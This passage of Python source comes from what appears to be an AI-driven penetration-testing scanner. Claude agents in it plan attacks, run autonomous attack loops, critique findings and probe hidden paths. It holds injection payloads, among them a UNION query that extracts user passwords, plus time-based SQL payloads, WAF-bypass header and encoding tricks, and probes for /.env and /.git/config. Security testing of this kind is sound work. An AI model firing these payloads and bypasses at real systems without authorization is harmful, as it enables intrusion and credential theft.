    await emit_scan_event(scan_id, "deepen_started", {
        "vuln_count": len(state.confirmed_vulns),
        "evidence_categories": len(state.raw_evidence),
    }, time.time() * 1000)

    # Compile current state summary for Claude's review
    vuln_summary = json.dumps([{
        "type": v.get("vulnType"), "endpoint": v.get("endpoint"),
        "severity": v.get("severity"), "verification": v.get("verification", "unverified")
    } for v in state.confirmed_vulns], default=str)[:4000]

    evidence_summary = json.dumps([{
        "category": e.get("category"), "test_count": e.get("test_count"),
        "sample": e.get("results", [])[:3]
    } for e in state.raw_evidence], default=str)[:4000]

    system = """You are an experienced penetration tester evaluating initial scan results.
Determine which targets warrant deeper investigation. Look for:
1. Endpoints returning 500 errors (server-side flaws to probe further)
2. Partial injection signals (nearly-successful payloads worth escalating)
3. Abnormal response size or timing variations (blind injection candidates)
4. Endpoints with insufficient authentication that may conceal additional vulnerabilities
5. Error messages revealing internal paths or technology details

Return JSON: {"targets": [{"endpoint": "/path", "method": "GET|POST", "reason": "why investigate", "technique": "what to try", "priority": 1-5}]}
Maximum 5 targets. Only include leads with genuine potential."""

    prompt = f"Current vulns: {vuln_summary}\n\nRaw evidence: {evidence_summary}"

    try:
        raw = await asyncio.to_thread(call_sonnet, prompt, system)
        plan = _extract_json(raw)
        if not plan:
            return

        targets = plan.get("targets", [])
        if not targets:
            return

        async with httpx.AsyncClient(follow_redirects=True, timeout=12,
                                      headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:
            for target in sorted(targets, key=lambda t: t.get("priority", 5))[:5]:
                endpoint = target.get("endpoint", "/")
                method = target.get("method", "GET").upper()
                reason = target.get("reason", "")
                technique = target.get("technique", "")
                full_url = endpoint if endpoint.startswith("http") else f"{target_url.rstrip('/')}{endpoint}"

                await emit_scan_event(scan_id, "deepen_target", {
                    "endpoint": endpoint, "method": method,
                    "reason": reason[:200], "technique": technique[:100],
                }, time.time() * 1000)

                # Execute a targeted ReAct loop focused on this particular endpoint
                focused_surface = AttackSurface(
                    endpoints=[{"path": endpoint, "method": method, "params": [], "statusCode": 200}],
                    forms=[], auth_flows=[], api_routes=[], tech_stack=attack_surface.tech_stack,
                    subdomains=[], cookies=attack_surface.cookies, headers=attack_surface.headers,
                    endpoint_headers={}
                )

                vulns_before = len(state.confirmed_vulns)
                await _react_attack_loop(scan_id, f"Deepen-{technique[:20]}", target_url, focused_surface, state, email)
                vulns_after = len(state.confirmed_vulns)

                await emit_scan_event(scan_id, "deepen_result", {
                    "endpoint": endpoint, "technique": technique[:100],
                    "new_vulns": vulns_after - vulns_before,
                }, time.time() * 1000)

    except Exception as e:
        print(f"[deepen-error] {e}")
        traceback.print_exc()


async def _adversarial_critique(scan_id: str, state: ScanState, target_url: str):
    """Feature 14: Adversarial Self-Critique — a skeptical agent scrutinizes every finding.

    An independent Claude instance evaluates each confirmed vulnerability and attempts to
    disprove it. This process weeds out false positives and reinforces legitimate findings.
    """
    vulns = state.confirmed_vulns
    if not vulns:
        return

    await emit_scan_event(scan_id, "agent_thought", {
        "thought": f"Adversarial reviewer examining {len(vulns)} findings to identify false positives..."
    }, time.time() * 1000)

    system = """You are a critical security auditor. Your role is to question vulnerability findings
and detect false positives. For each finding, assess:

1. Is the supporting evidence sufficient to validate this vulnerability?
2. Could there be a benign explanation for the observed behavior?
3. Is the assigned severity level appropriate?

Return JSON: {"verdict": "CONFIRMED|DOWNGRADE|REJECT", "confidence": 0-100,
"reasoning": "why", "adjusted_severity": "critical|high|medium|low|null"}

Be thorough but fair-minded. Genuine vulnerabilities should be upheld. Only reject findings
where there is clear evidence of a false positive (e.g., error messages that are standard framework responses,
not true injection indicators)."""

    rejected = 0
    downgraded = 0

    for i, vuln in enumerate(vulns[:15]):  # Review up to 15
        try:
            prompt = f"""Review this finding:
- Type: {vuln.get('vulnType')}
- Severity: {vuln.get('severity')}
- Endpoint: {vuln.get('method')} {vuln.get('endpoint')}
- Payload: {vuln.get('payload', '')[:200]}
- Proof: {vuln.get('proof', '')[:300]}
- CWE: {vuln.get('cwe', '')}
- Verification: {vuln.get('verification', 'none')}"""

            raw = await asyncio.to_thread(call_haiku, prompt, system)
            review = _extract_json(raw)
            if not review:
                continue

            verdict = review.get("verdict", "CONFIRMED")
            confidence = review.get("confidence", 50)
            reasoning = review.get("reasoning", "")
            adjusted_severity = review.get("adjusted_severity")

            await emit_scan_event(scan_id, "adversarial_challenge", {
                "vuln_index": i, "vuln_type": vuln.get("vulnType"),
                "verdict": verdict, "confidence": confidence,
                "reasoning": reasoning[:200],
            }, time.time() * 1000)

            if verdict == "REJECT" and confidence >= 70:
                vuln["adversarial_verdict"] = "rejected"
                vuln["adversarial_reasoning"] = reasoning
                rejected += 1
            elif verdict == "DOWNGRADE" and adjusted_severity:
                vuln["severity"] = adjusted_severity
                vuln["adversarial_verdict"] = "downgraded"
                vuln["adversarial_reasoning"] = reasoning
                downgraded += 1
            else:
                vuln["adversarial_verdict"] = "confirmed"

        except Exception as e:
            print(f"[adversarial-error] vuln {i}: {e}")
            continue

    # Filter out rejected vulnerabilities
    if rejected > 0:
        state.confirmed_vulns = [v for v in state.confirmed_vulns if v.get("adversarial_verdict") != "rejected"]

    # Recompute the risk score after filtering
    state.risk_score = min(100, sum(
        SEVERITY_WEIGHTS.get(v.get("severity", "medium"), 2)
        for v in state.confirmed_vulns
    ))

    await emit_scan_event(scan_id, "adversarial_verdict", {
        "reviewed": min(len(vulns), 15),
        "rejected": rejected, "downgraded": downgraded,
        "remaining": len(state.confirmed_vulns),
        "adjusted_risk_score": state.risk_score,
    }, time.time() * 1000)

    await emit_scan_event(scan_id, "risk_score_update", {
        "score": state.risk_score
    }, time.time() * 1000)


async def _process_delegated_tasks(scan_id: str, state: ScanState, target_url: str, email: str):
    """Feature 15: Execute cross-agent delegated tasks.

    Once all analyzers have finished, inspect the task queue for any tasks that agents
    assigned to one another and carry them out.
    """
    tasks = [t for t in state.task_queue if t["status"] == "pending"]
    if not tasks:
        return

    await emit_scan_event(scan_id, "agent_thought", {
        "thought": f"Executing {len(tasks)} inter-agent delegated tasks..."
    }, time.time() * 1000)

    async with httpx.AsyncClient(follow_redirects=True, timeout=12,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:
        for task in tasks[:10]:  # Max 10 delegated tasks
            try:
                task_desc = task.get("task", "")
                context = task.get("context", {})
                from_agent = task.get("from", "")
                to_agent = task.get("to", "")

                # Have Claude interpret and carry out the task
                system = f"""You are the {to_agent} agent. A fellow agent ({from_agent}) has assigned a task to you.
Carry out the task and return results as JSON:
{{"action": "HTTP", "method": "GET|POST", "url": "full_url", "params": {{}}, "body": {{}}}}
or {{"action": "SKIP", "reason": "why skip"}}"""

                prompt = f"Task: {task_desc}\nContext: {json.dumps(context, default=str)[:1000]}\nTarget: {target_url}"

                raw = await asyncio.to_thread(call_haiku, prompt, system)
                action = _extract_json(raw)
                if not action:
                    state.complete_task(task)
                    continue
                if action.get("action") == "HTTP":
                    url = action.get("url", target_url)
                    method = action.get("method", "GET").upper()
                    if method in ("POST", "PUT"):
                        resp = await client.request(method, url, json=action.get("body", {}), timeout=10)
                    else:
                        resp = await client.request(method, url, params=action.get("params", {}), timeout=10)

                    # Share the result as intelligence
                    await state.post_intel(to_agent, "task_result", {
                        "original_task": task_desc[:100],
                        "status": resp.status_code,
                        "body_preview": resp.text[:200],
                    }, scan_id)

                state.complete_task(task)

            except Exception as e:
                print(f"[delegated-task-error] {e}")
                state.complete_task(task)


async def _autonomous_scope_expansion(scan_id: str, state: ScanState, attack_surface: AttackSurface,
                                       target_url: str):
    """Feature 17: Autonomous Scope Expansion — uncover additional attack vectors.

    Following the initial analysis, probe for related endpoints, alternate API versions, and concealed paths
    that were not identified during reconnaissance. Leverage confirmed vulnerability findings to steer discovery.
    """
    parsed = urlparse(target_url)
    base_url = f"{parsed.scheme}://{parsed.netloc}"

    await emit_scan_event(scan_id, "agent_thought", {
        "thought": "Broadening attack scope — probing for concealed paths, alternate API versions, and additional endpoints..."
    }, time.time() * 1000)

    # Well-known hidden paths to check
    hidden_paths = [
        "/.env", "/.git/config", "/robots.txt", "/sitemap.xml",
        "/api/swagger.json", "/api/docs", "/api/openapi.json",
        "/graphql", "/api/graphql", "/.well-known/security.txt",
        "/admin", "/dashboard", "/debug", "/health", "/status",
        "/api/v2/", "/api/v1/", "/api/internal/",
        "/backup", "/dump", "/.DS_Store", "/wp-admin",
        "/actuator", "/actuator/health", "/actuator/env",
        "/server-status", "/server-info",
    ]

    # Discover alternate API versions by varying version numbers in existing paths
    existing_paths = {ep.get("path", "") for ep in attack_surface.endpoints}
    version_expansions = []
    for path in existing_paths:
        if "/v1/" in path:
            version_expansions.append(path.replace("/v1/", "/v2/"))
            version_expansions.append(path.replace("/v1/", "/v3/"))
        elif "/v2/" in path:
            version_expansions.append(path.replace("/v2/", "/v1/"))
            version_expansions.append(path.replace("/v2/", "/v3/"))

    all_probes = hidden_paths + version_expansions[:20]
    discovered = []

    async with httpx.AsyncClient(follow_redirects=False, timeout=8,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:
        sem = asyncio.Semaphore(10)

        async def probe(path):
            async with sem:
                full_url = f"{base_url}{path}"
                try:
                    resp = await client.get(full_url, timeout=6)
                    if resp.status_code in (200, 301, 302, 401, 403):
                        return {"path": path, "status": resp.status_code, "size": len(resp.text),
                                "content_type": resp.headers.get("content-type", "")}
                except Exception:
                    pass
                return None

        results = await asyncio.gather(*[probe(p) for p in all_probes], return_exceptions=True)

        for r in results:
            if isinstance(r, dict):
                discovered.append(r)

    if discovered:
        # Keep only noteworthy results (exclude generic 404 responses)
        interesting = [d for d in discovered if d["status"] != 404]
        state.expanded_targets.extend([d["path"] for d in interesting])

        for d in interesting[:10]:
            await emit_scan_event(scan_id, "scope_expansion", {
                "path": d["path"], "status": d["status"],
                "content_type": d.get("content_type", ""),
                "size": d.get("size", 0),
            }, time.time() * 1000)

            # Flag high-impact discoveries
            if d["path"] in ("/.env", "/.git/config") and d["status"] == 200:
                await state.add_vuln({
                    "vulnType": "Sensitive File Exposure",
                    "severity": "critical",
                    "endpoint": d["path"],
                    "method": "GET",
                    "payload": f"Direct access to {d['path']}",
                    "proof": f"Sensitive file accessible (HTTP {d['status']}, {d['size']} bytes)",
                    "cwe": "CWE-538",
                })
            elif d["path"] in ("/api/swagger.json", "/api/openapi.json", "/api/docs") and d["status"] == 200:
                await state.post_intel("ScopeExpansion", "tech_detail", {
                    "type": "api_docs", "path": d["path"]
                }, scan_id)
            elif d["path"] in ("/actuator/env", "/actuator") and d["status"] == 200:
                await state.add_vuln({
                    "vulnType": "Actuator Exposure",
                    "severity": "high",
                    "endpoint": d["path"],
                    "method": "GET",
                    "payload": f"Direct access to {d['path']}",
                    "proof": f"Spring Actuator endpoint exposed (HTTP {d['status']})",
                    "cwe": "CWE-200",
                })

        await emit_scan_event(scan_id, "agent_thought", {
            "thought": f"Scope expansion discovered {len(interesting)} reachable hidden paths"
        }, time.time() * 1000)


async def _save_technique_memory(scan_id: str, state: ScanState, target_url: str):
    """Feature 16: Persist technique effectiveness data to Supermemory for use in subsequent scans."""
    if not state.technique_results:
        return

    try:
        # Compile a summary of successful and unsuccessful techniques
        successful = [t for t in state.technique_results if t["success"]]
        failed = [t for t in state.technique_results if not t["success"]]

        tech_summary = {
            "scan_id": scan_id,
            "target": target_url,
            "tech_stack": {},  # Will be filled if available
            "successful_techniques": [
                {"technique": t["technique"], "target_type": t["target_type"], "details": t["details"]}
                for t in successful[:20]
            ],
            "failed_techniques": [
                {"technique": t["technique"], "target_type": t["target_type"]}
                for t in failed[:10]
            ],
        }

        await emit_scan_event(scan_id, "technique_learned", {
            "successful_count": len(successful),
            "failed_count": len(failed),
            "top_techniques": [t["technique"] for t in successful[:5]],
        }, time.time() * 1000)

        # Persist to Supermemory
        await scan_memory.save_scan_findings(target_url, {
            "scan_id": scan_id,
            "date": datetime.utcnow().isoformat(),
            "technique_memory": tech_summary,
            "vulns": [dict(v) for v in state.confirmed_vulns],
            "clean": [],
        })

    except Exception as e:
        print(f"[technique-memory-error] {e}")


async def run_scan(scan_id: str, target_url: str, email: str):
    """Run the complete Phantom scanning pipeline from start to finish."""
    start_time = time.time()
    state = ScanState(scan_id, target_url)

    try:
        await create_scan_record(scan_id, target_url)

        await emit_scan_event(scan_id, "agent_thought", {
            "thought": "Setting up Phantom scan environment..."
        }, time.time() * 1000)

        # Phase 0: Sandbox provisioning
        sandbox = await daytona_manager.create_scan_sandbox(scan_id)

        # Phase 1: Load historical scan context
        memory_context = await scan_memory.load_target_context(target_url)
        if memory_context.confirmed_vulns:
            await emit_scan_event(scan_id, "agent_thought", {
                "thought": f"Retrieved {len(memory_context.confirmed_vulns)} findings from prior scans"
            }, time.time() * 1000)

        # Phase 2: Black-box reconnaissance
        attack_surface = await black_box_recon(target_url, scan_id, memory_context)

        # Broadcast reconnaissance summary with complete attack surface statistics
        await emit_scan_event(scan_id, "recon_summary", {
            "endpoints": len(attack_surface.endpoints),
            "forms": len(attack_surface.forms),
            "authFlows": len(attack_surface.auth_flows),
            "apiRoutes": len(attack_surface.api_routes),
            "subdomains": len(attack_surface.subdomains),
            "techStack": attack_surface.tech_stack,
            "cookies": len(attack_surface.cookies),
            "securityHeaders": {
                path: {
                    "hsts": "strict-transport-security" in {k.lower(): v for k, v in hdrs.items()},
                    "csp": "content-security-policy" in {k.lower(): v for k, v in hdrs.items()},
                    "xfo": "x-frame-options" in {k.lower(): v for k, v in hdrs.items()},
                    "xcto": "x-content-type-options" in {k.lower(): v for k, v in hdrs.items()},
                    "cors": "access-control-allow-origin" in {k.lower(): v for k, v in hdrs.items()},
                }
                for path, hdrs in list(attack_surface.endpoint_headers.items())[:20]
            },
        }, time.time() * 1000)

        if not attack_surface.endpoints:
            await emit_scan_event(scan_id, "agent_thought", {
                "thought": "Zero endpoints found. Unable to proceed with the scan."
            }, time.time() * 1000)
            await update_scan_record(scan_id, status="complete", riskScore=0, vulnCount=0)
            await emit_scan_event(scan_id, "scan_complete", {
                "vulnCount": 0, "riskScore": 0,
                "duration": time.time() - start_time,
                "endpointsDiscovered": 0,
            }, time.time() * 1000)
            return {"scanId": scan_id, "status": "complete", "vulnCount": 0, "riskScore": 0}

        # Phase 2.5: Adaptive Attack Planner — Claude selects which analyzers to execute
        analyzers = await _plan_attack_strategy(scan_id, attack_surface, state)

        # Phase 3: Concurrent vulnerability analysis — each analyzer emits its own events independently
        await emit_scan_event(scan_id, "agent_thought", {
            "thought": f"Deploying {len(analyzers)} vulnerability analyzers targeting {len(attack_surface.endpoints)} endpoints..."
        }, time.time() * 1000)

        # Send recon handoff notifications to all analyzers
        ep_count = len(attack_surface.endpoints)
        form_count = len(attack_surface.forms)
        analyzer_names = [f"{name} Analyzer" for name, _ in analyzers]
        for aname in analyzer_names:
            await _emit_agent_message(scan_id, "Recon", aname,
                f"Discovered {ep_count} endpoints, {form_count} forms. Commencing analysis.",
                "handoff")

        tasks = []
        for name, fn in analyzers:
            tasks.append(_run_analyzer(name, fn, attack_surface, state, scan_id, target_url, email))

        await asyncio.gather(*tasks, return_exceptions=True)

        # Additionally perform deep security header analysis
        await _check_security_headers_deep(attack_surface, state, scan_id, target_url, email)

        # Phase 3.1: ReAct Attack Loops — self-directed multi-turn attacks for each analyzer
        await emit_scan_event(scan_id, "agent_thought", {
            "thought": "Initiating ReAct autonomous attack loops for in-depth exploitation..."
        }, time.time() * 1000)
        react_analyzers = [name for name, _ in analyzers if name in ("Injection", "XSS", "Auth")]
        react_tasks = [
            _react_attack_loop(scan_id, name, target_url, attack_surface, state, email)
            for name in react_analyzers
        ]
        await asyncio.gather(*react_tasks, return_exceptions=True)

        # Phase 3.15: Handle delegated tasks from inter-agent communication
        try:
            await _process_delegated_tasks(scan_id, state, target_url, email)
        except Exception as e:
            print(f"[delegated-tasks-error] {e}")

        # Phase 3.2: Autonomous Scope Expansion — uncover hidden paths and API versions
        try:
            await _autonomous_scope_expansion(scan_id, state, attack_surface, target_url)
        except Exception as e:
            print(f"[scope-expansion-error] {e}")

        # Phase 3.25: Finding Verification — secondary agent reproduces each vulnerability
        if state.confirmed_vulns:
            await emit_scan_event(scan_id, "agent_thought", {
                "thought": f"Cross-checking {len(state.confirmed_vulns)} findings using alternative payloads..."
            }, time.time() * 1000)
            try:
                await _verify_findings(scan_id, state, target_url)
            except Exception as e:
                print(f"[verify-phase-error] {e}")
                traceback.print_exc()

        # Phase 3.3: Adversarial Self-Critique — skeptic agent challenges findings
        if state.confirmed_vulns:
            await emit_scan_event(scan_id, "agent_thought", {
                "thought": f"Adversarial critic reviewing {len(state.confirmed_vulns)} findings..."
            }, time.time() * 1000)
            try:
                await _adversarial_critique(scan_id, state, target_url)
            except Exception as e:
                print(f"[adversarial-error] {e}")
                traceback.print_exc()

        # Phase 3.4: Iterative Deepening — Claude decides what to investigate further
        try:
            await _iterative_deepening(scan_id, state, attack_surface, target_url, email)
        except Exception as e:
            print(f"[deepen-error] {e}")
            traceback.print_exc()

        # Phase 3.5: Exploit Chains — chain confirmed vulns together
        if len(state.confirmed_vulns) >= 2:
            await emit_scan_event(scan_id, "agent_thought", {
                "thought": "Attempting multi-step exploit chains..."
            }, time.time() * 1000)
            try:
                await _attempt_exploit_chains(scan_id, state, target_url)
            except Exception as e:
                print(f"[chain-phase-error] {e}")
                traceback.print_exc()

        # Phase 3.75: Visual Proof Generation
        if state.confirmed_vulns:
            await emit_scan_event(scan_id, "agent_thought", {
                "thought": f"Generating visual exploit proofs for {len(state.confirmed_vulns)} vulnerabilities..."
            }, time.time() * 1000)
            try:
                proof_agent = ProofAgent(scan_id, target_url)
                enriched_vulns = await proof_agent.generate_proofs(
                    [dict(v) for v in state.confirmed_vulns]
                )
                state.confirmed_vulns = enriched_vulns
            except Exception as e:
                print(f"[proof-phase-error] {e}")
                traceback.print_exc()

        # Phase 4: Report
        for name in analyzer_names:
            await _emit_agent_message(scan_id, "Report Agent", name,
                "Compiling final report from all findings.", "request")
        await emit_scan_event(scan_id, "agent_thought", {
            "thought": f"Generating report. {len(state.confirmed_vulns)} vulnerabilities confirmed."
        }, time.time() * 1000)

        report = await _generate_report(target_url, attack_surface, state, start_time)

        if email:
            try:
                await send_report(report, target_url, email)
            except Exception as e:
                print(f"[report-email-error] {e}")

        # Save technique memory + findings to Supermemory
        try:
            await _save_technique_memory(scan_id, state, target_url)
        except Exception as e:
            print(f"[technique-memory-save-error] {e}")

        clean_endpoints = [
            ep.get("path", "") for ep in attack_surface.endpoints
            if ep.get("path", "") not in [v.get("endpoint") for v in state.confirmed_vulns]
        ]
        await scan_memory.save_scan_findings(target_url, {
            "scan_id": scan_id,
            "date": datetime.utcnow().isoformat(),
            "vulns": state.confirmed_vulns,
            "clean": clean_endpoints,
            "endpoints": [ep.get("path", "") for ep in attack_surface.endpoints],
        })

        # Finalize
        await update_scan_record(scan_id, status="complete",
                                  riskScore=state.risk_score,
                                  vulnCount=len(state.confirmed_vulns))

        await emit_scan_event(scan_id, "scan_complete", {
            "vulnCount": len(state.confirmed_vulns),
            "riskScore": state.risk_score,
            "duration": time.time() - start_time,
            "endpointsDiscovered": len(attack_surface.endpoints),
        }, time.time() * 1000)

        await daytona_manager.destroy_sandbox(sandbox.id)

        return {
            "scanId": scan_id,
            "status": "complete",
            "vulnCount": len(state.confirmed_vulns),
            "riskScore": state.risk_score,
            "report": report,
            "findings": [dict(v) for v in state.confirmed_vulns],
        }

    except Exception as e:
        print(f"[scan-error] Scan {scan_id} failed: {e}")
        traceback.print_exc()
        await emit_scan_event(scan_id, "agent_thought", {
            "thought": f"Scan error: {str(e)}"
        }, time.time() * 1000)
        await update_scan_record(scan_id, status="failed")
        raise


async def _run_analyzer(name: str, fn, attack_surface, state, scan_id, target_url, email):
    """Wrapper that logs analyzer start/end and catches errors."""
    agent_name = f"{name} Analyzer"
    start_ts = time.time()

    # Calculate test count estimate based on analyzer type
    ep_count = len(attack_surface.endpoints)
    form_count = len(attack_surface.forms)
    test_estimates = {
        "Injection": form_count * 4 + len(attack_surface.api_routes) * 2 + form_count * 2,
        "XSS": ep_count * 4 + form_count * 2 + 10,
        "Auth": len(attack_surface.auth_flows) * 8 + len(attack_surface.auth_flows),
        "SSRF": ep_count * 12,
        "IDOR": ep_count * 4 + len(attack_surface.api_routes) * 2,
        "Architecture": 1,
        "Open Redirect": ep_count * 6,
        "XXE": ep_count * 4,
        "Prototype Pollution": len(attack_surface.api_routes) * 5,
    }
    est_tests = max(test_estimates.get(name, ep_count), 1)

    await emit_scan_event(scan_id, "analyzer_started", {
        "analyzer": name,
        "estimatedTests": est_tests,
        "endpointCount": ep_count,
    }, time.time() * 1000)
    await emit_scan_event(scan_id, "agent_thought", {
        "thought": f"[{name}] Analysis started — testing {est_tests} attack vectors"
    }, time.time() * 1000)
    await _emit_agent_message(scan_id, agent_name, "Recon",
        f"Received attack surface. Beginning {name.lower()} analysis.", "request")

    vulns_before = len(state.confirmed_vulns)
    try:
        await fn(attack_surface, state, scan_id, target_url, email)
        vulns_found = len(state.confirmed_vulns) - vulns_before
        duration = round(time.time() - start_ts, 1)

        await emit_scan_event(scan_id, "analyzer_complete", {
            "analyzer": name,
            "vulnsFound": vulns_found,
            "duration": duration,
        }, time.time() * 1000)
        await _emit_agent_message(scan_id, agent_name, "Report Agent",
            f"{name} analysis complete. Found {vulns_found} issues in {duration}s.", "finding")
        await emit_scan_event(scan_id, "agent_thought", {
            "thought": f"[{name}] Analysis complete — {vulns_found} findings in {duration}s"
        }, time.time() * 1000)
    except Exception as e:
        print(f"[{name}-error] {e}")
        traceback.print_exc()
        duration = round(time.time() - start_ts, 1)
        await emit_scan_event(scan_id, "analyzer_complete", {
            "analyzer": name,
            "vulnsFound": 0,
            "duration": duration,
            "error": str(e)[:100],
        }, time.time() * 1000)
        await emit_scan_event(scan_id, "agent_thought", {
            "thought": f"[{name}] Analysis error: {str(e)[:100]}"
        }, time.time() * 1000)


async def _waf_bypass(scan_id: str, client: httpx.AsyncClient, endpoint: str, full_url: str,
                      method: str, original_payload: str, category: str, state: ScanState):
    """Feature 3: WAF Bypass — try bypass techniques when a 403 is returned."""
    await emit_scan_event(scan_id, "waf_detected", {
        "endpoint": endpoint, "method": method, "category": category,
    }, time.time() * 1000)

    from urllib.parse import quote

    techniques = [
        # Header rotation
        ("header_xff", {"X-Forwarded-For": "127.0.0.1", "X-Originating-IP": "127.0.0.1"}, original_payload, method),
        ("header_xorigurl", {"X-Original-URL": endpoint, "X-Rewrite-URL": endpoint}, original_payload, method),
        # Encoding bypass
        ("url_encode", {}, quote(original_payload), method),
        ("double_encode", {}, quote(quote(original_payload)), method),
        # Method switch
        ("method_switch", {}, original_payload, "PUT" if method == "POST" else "POST"),
        # Path manipulation
        ("path_double_slash", {}, original_payload, method),  # will modify URL
        ("path_dot_segment", {}, original_payload, method),   # will modify URL
    ]

    for technique_name, extra_headers, payload, req_method in techniques:
        try:
            headers = {"User-Agent": "Mozilla/5.0 Phantom/1.0"}
            headers.update(extra_headers)

            target = full_url
            if technique_name == "path_double_slash":
                target = full_url.replace("://", "://PLACEHOLDER", 1).replace("/", "//", 1).replace("://PLACEHOLDER", "://", 1)
            elif technique_name == "path_dot_segment":
                target = full_url + "/..;/" + endpoint.lstrip("/")

            if req_method.upper() in ("POST", "PUT", "PATCH"):
                resp = await client.request(req_method, target, data={"payload": payload}, headers=headers, timeout=10)
            else:
                resp = await client.request(req_method, target, params={"q": payload}, headers=headers, timeout=10)

            success = resp.status_code != 403
            await emit_scan_event(scan_id, "waf_bypass_attempt", {
                "technique": technique_name, "status": resp.status_code, "success": success,
                "endpoint": endpoint, "category": category,
            }, time.time() * 1000)

            if success:
                return resp
        except Exception:
            continue

    return None


async def _emit_attempt(scan_id: str, endpoint: str, method: str, vuln_type: str, payload: str):
    """Emit an exploit attempt event."""
    await emit_scan_event(scan_id, "exploit_attempt", {
        "endpoint": endpoint,
        "method": method,
        "vulnType": vuln_type,
        "payload": str(payload)[:200],
    }, time.time() * 1000)


async def _emit_http_request(scan_id: str, method: str, endpoint: str, status: int, duration_ms: float, analyzer: str, anomaly: str = ""):
    """Emit an HTTP request event for the network waterfall."""
    await emit_scan_event(scan_id, "http_request", {
        "method": method,
        "endpoint": endpoint,
        "status": status,
        "durationMs": round(duration_ms),
        "analyzer": analyzer,
        "anomaly": anomaly,
    }, time.time() * 1000)


async def _analyze_injection(attack_surface: AttackSurface, state: ScanState, scan_id: str, target_url: str, email: str):
    """Test for SQL injection and command injection on POST endpoints and forms."""
    # Intel Board: check for credentials from other agents
    cred_intel = state.get_intel("credentials")
    if cred_intel:
        await emit_scan_event(scan_id, "intel_consumed", {
            "consumer": "Injection", "intel_type": "credentials", "count": len(cred_intel)
        }, time.time() * 1000)

    payloads = [
        # Classic SQL Injection
        ("' OR '1'='1", "SQL Injection"),
        ("' OR 1=1--", "SQL Injection"),
        ("1' AND '1'='1", "SQL Injection"),
        ("'; WAITFOR DELAY '0:0:3'--", "Blind SQL Injection"),
        # UNION-based
        ("' UNION SELECT NULL,NULL,NULL--", "UNION SQL Injection"),
        ("' UNION SELECT 1,username,password FROM users--", "UNION SQL Injection"),
        ("1 UNION ALL SELECT NULL,@@version--", "UNION SQL Injection"),
        # Error-based
        ("' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--", "Error-based SQL Injection"),
        ("' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(VERSION(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--", "Error-based SQL Injection"),
        # NoSQL Injection
        ('{"$gt":""}', "NoSQL Injection"),
        ('{"$ne":""}', "NoSQL Injection"),
        ('{"$regex":".*"}', "NoSQL Injection"),
        # Template Injection (SSTI)
        ("{{7*7}}", "Template Injection"),
        ("${7*7}", "Template Injection"),
        ("<%= 7*7 %>", "Template Injection"),
        ("#{7*7}", "Template Injection"),
        # LDAP Injection
        ("*)(objectClass=*)", "LDAP Injection"),
        ("admin)(&)", "LDAP Injection"),
    ]

    sql_indicators = [
        "sql syntax", "mysql", "sqlite", "postgresql", "mariadb",
        "ora-", "unclosed quotation", "unexpected end", "syntax error",
        "sql error", "database error", "sequelize", "prisma",
        "typeorm", "sqlstate", "pg_", "relation \"",
        # NoSQL indicators
        "mongoerror", "bson", "mongo", "cast to objectid",
        # Template injection indicators
        "49",  # 7*7 result
        "jinja2", "mako", "freemarker", "velocity", "thymeleaf",
        # LDAP indicators
        "ldap", "invalid dn", "distinguished name",
    ]

    test_results = []  # Collect for Claude analysis
    tests_run = 0

    async with httpx.AsyncClient(follow_redirects=True, timeout=12,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:

        # Test forms with POST actions
        for form in attack_surface.forms:
            action = form.get("action", "")
            if not action:
                continue
            fields = form.get("fields", [])
            if not fields:
                continue

            full_url = action if action.startswith("http") else f"{target_url.rstrip('/')}{action}"

            for payload, vuln_type in payloads:
                await _emit_attempt(scan_id, action, "POST", vuln_type, payload)

                # Build form data with payload in all fields
                form_data = {}
                for f in fields:
                    fname = f.get("name", "") if isinstance(f, dict) else str(f)
                    form_data[fname] = payload

                try:
                    t_start = time.time()
                    resp = await client.post(full_url, data=form_data, timeout=10)
                    t_dur = (time.time() - t_start) * 1000
                    # WAF Bypass: retry on 403
                    if resp.status_code == 403:
                        bypass_resp = await _waf_bypass(scan_id, client, action, full_url, "POST", payload, "Injection", state)
                        if bypass_resp:
                            resp = bypass_resp
                            t_dur = 0
                    body = resp.text.lower()

                    anomaly = ""
                    if any(ind in body for ind in sql_indicators):
                        anomaly = "SQL error in response"
                    elif resp.status_code >= 500:
                        anomaly = f"Server error {resp.status_code}"
                    tests_run += 1
                    # Only emit http_request for anomalies or every 8th request
                    if anomaly or tests_run % 8 == 1:
                        await _emit_http_request(scan_id, "POST", action, resp.status_code, t_dur, "Injection", anomaly)
                    if tests_run % 5 == 0:
                        await emit_scan_event(scan_id, "analyzer_progress", {
                            "analyzer": "Injection",
                            "testsRun": tests_run,
                            "vulnsFound": len(state.confirmed_vulns),
                        }, time.time() * 1000)

                    test_results.append({
                        "endpoint": action, "method": "POST", "payload": payload,
                        "status": resp.status_code, "body_snippet": body[:500],
                        "content_type": resp.headers.get("content-type", ""),
                    })

                    if any(ind in body for ind in sql_indicators):
                        await state.add_vuln({
                            "vulnType": vuln_type,
                            "severity": "critical",
                            "endpoint": action,
                            "method": "POST",
                            "payload": payload,
                            "proof": f"HTTP {resp.status_code} — SQL error indicator in response body",
                            "cwe": "CWE-89",
                        }, email)
                        break

                    # Also try as JSON
                    try:
                        resp2 = await client.post(full_url, json=form_data, timeout=10)
                        body2 = resp2.text.lower()

                        test_results.append({
                            "endpoint": action, "method": "POST (JSON)", "payload": payload,
                            "status": resp2.status_code, "body_snippet": body2[:500],
                            "content_type": resp2.headers.get("content-type", ""),
                        })

                        if any(ind in body2 for ind in sql_indicators):
                            await state.add_vuln({
                                "vulnType": vuln_type,
                                "severity": "critical",
                                "endpoint": action,
                                "method": "POST",
                                "payload": payload,
                                "proof": f"HTTP {resp2.status_code} — SQL error indicator in JSON response",
                                "cwe": "CWE-89",
                            }, email)
                            break
                    except Exception:
                        pass

                except Exception:
                    continue

        # Response differential analysis — timing + size
        timing_payloads = [
            ("1' AND SLEEP(3)--", "Time-based Blind SQL Injection"),
            ("1'; WAITFOR DELAY '0:0:3'--", "Time-based Blind SQL Injection"),
        ]

        for form in attack_surface.forms[:5]:  # Limit to 5 forms for timing tests
            action = form.get("action", "")
            fields = form.get("fields", [])
            if not action or not fields:
                continue

            full_url = action if action.startswith("http") else f"{target_url.rstrip('/')}{action}"

